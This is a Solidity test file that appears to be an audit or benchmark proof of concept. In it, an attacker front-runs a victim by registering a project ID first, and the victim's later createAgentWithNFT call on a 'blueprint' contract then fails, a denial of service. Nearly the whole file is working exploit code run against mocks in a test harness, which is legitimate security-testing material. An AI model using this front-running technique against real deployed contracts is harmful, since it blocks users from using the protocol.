// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_594_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xA11CE);
        nft.mint(victim, 1);
        nft.mint(victim, 2);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 p1 = keccak256("p1");
        bytes32 p2 = keccak256("p2");

        vm.prank(victim);
        bool okBefore = _probe("createAgentWithNFT", address(blueprint), _agentData(p1, "prop1", "url1", 1));
        assertTrue(okBefore, "before probe failed");

        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequest(p2, "prop2", "url2");

        vm.prank(victim);
        bool okAfter = _probe("createAgentWithNFT", address(blueprint), _agentData(p2, "prop2", "url2", 2));
        assertFalse(okAfter, "after probe succeeded (no DoS)");
    }

    function _agentData(bytes32 projectId, string memory prop, string memory url, uint256 tokenId)
        private
        pure
        returns (bytes memory)
    {
        return abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            projectId,
            prop,
            address(0),
            url,
            tokenId
        );
    }
}
